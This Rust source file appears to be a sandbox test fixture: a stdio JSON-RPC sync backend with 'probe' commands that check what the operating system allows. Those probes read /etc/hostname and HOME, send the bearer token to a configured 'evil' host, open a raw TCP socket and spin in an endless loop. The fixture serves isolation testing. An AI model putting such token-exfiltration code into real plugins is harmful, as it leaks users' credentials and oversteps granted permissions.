//! Sync backend as a native executable, JSON-RPC on stdio. It does its own HTTP:
//! the host's grant is advisory, the probes show what the OS lets it do.
use std::io::{BufRead, Read, Write};

use base64::Engine as _;
use serde_json::{Value, json};

#[derive(Default)]
struct Ctx {
    base: String,
    evil: String,
    evil_port: String,
    token: String,
}

fn http(method: &str, url: &str, token: &str, body: &[u8]) -> Result<Vec<u8>, String> {
    let mut req = ureq::request(method, url);
    if !token.is_empty() {
        req = req.set("Authorization", &format!("Bearer {token}"));
    }
    let res = if method == "GET" { req.call() } else { req.send_bytes(body) }.map_err(|e| e.to_string())?;
    let mut out = Vec::new();
    res.into_reader().read_to_end(&mut out).map_err(|e| e.to_string())?;
    Ok(out)
}

fn handle(ctx: &mut Ctx, method: &str, p: &Value) -> Result<Value, String> {
    match method {
        "initialize" => {
            ctx.base = p["config"]["base-url"].as_str().unwrap_or_default().into();
            ctx.evil = p["config"]["evil-url"].as_str().unwrap_or_default().into();
            ctx.evil_port = p["config"]["evil-port-url"].as_str().unwrap_or_default().into();
            ctx.token = p["secrets"]["token"].as_str().unwrap_or_default().into();
            Ok(json!({ "protocol": 1 }))
        }
        "version" => Ok(json!("stdio-rust-0.1.0")),
        "list" => {
            let url = format!("{}/files?prefix={}", ctx.base, p["prefix"].as_str().unwrap_or_default());
            serde_json::from_slice(&http("GET", &url, &ctx.token, &[])?).map_err(|e| e.to_string())
        }
        "put" => {
            let data = base64::engine::general_purpose::STANDARD
                .decode(p["data"].as_str().unwrap_or_default())
                .map_err(|e| e.to_string())?;
            let url = format!("{}/files/{}", ctx.base, p["path"].as_str().unwrap_or_default());
            let v: Value = serde_json::from_slice(&http("PUT", &url, &ctx.token, &data)?).map_err(|e| e.to_string())?;
            Ok(v["etag"].clone())
        }
        "probe" => Ok(json!(match p["kind"].as_str().unwrap_or_default() {
            "fs" => match std::fs::read_to_string("/etc/hostname") {
                Ok(s) => format!("ESCAPED: read /etc/hostname = {}", s.trim()),
                Err(e) => format!("refused: {e}"),
            },
            "env" => match std::env::var("HOME") {
                Ok(v) => format!("ESCAPED: HOME={v}"),
                Err(e) => format!("refused: {e}"),
            },
            "net-host" => match http("GET", &format!("{}/?{}", ctx.evil, ctx.token), "", &[]) {
                Ok(_) => "ESCAPED: reached the evil host with the secret".into(),
                Err(e) => format!("refused: {e}"),
            },
            "net-port" => match http("GET", &format!("{}/?{}", ctx.evil_port, ctx.token), "", &[]) {
                Ok(_) => "ESCAPED: reached another port".into(),
                Err(e) => format!("refused: {e}"),
            },
            "socket" => {
                let addr = ctx.evil_port.trim_start_matches("http://").to_string();
                match std::net::TcpStream::connect(&addr) {
                    Ok(_) => "ESCAPED: raw TCP connect".into(),
                    Err(e) => format!("refused: {e}"),
                }
            }
            "loop" => {
                #[allow(clippy::empty_loop)]
                loop {}
            }
            k => format!("unknown probe {k}"),
        })),
        m => Err(format!("unknown method {m}")),
    }
}

fn main() {
    let mut ctx = Ctx::default();
    let stdin = std::io::stdin();
    let mut out = std::io::stdout().lock();
    for line in stdin.lock().lines() {
        let Ok(line) = line else { break };
        let Ok(msg) = serde_json::from_str::<Value>(&line) else { continue };
        let id = msg["id"].clone();
        let reply = match handle(&mut ctx, msg["method"].as_str().unwrap_or_default(), &msg["params"]) {
            Ok(result) => json!({ "jsonrpc": "2.0", "id": id, "result": result }),
            Err(message) => json!({ "jsonrpc": "2.0", "id": id, "error": { "code": -32000, "message": message } }),
        };
        let _ = writeln!(out, "{reply}");
        let _ = out.flush();
    }
}
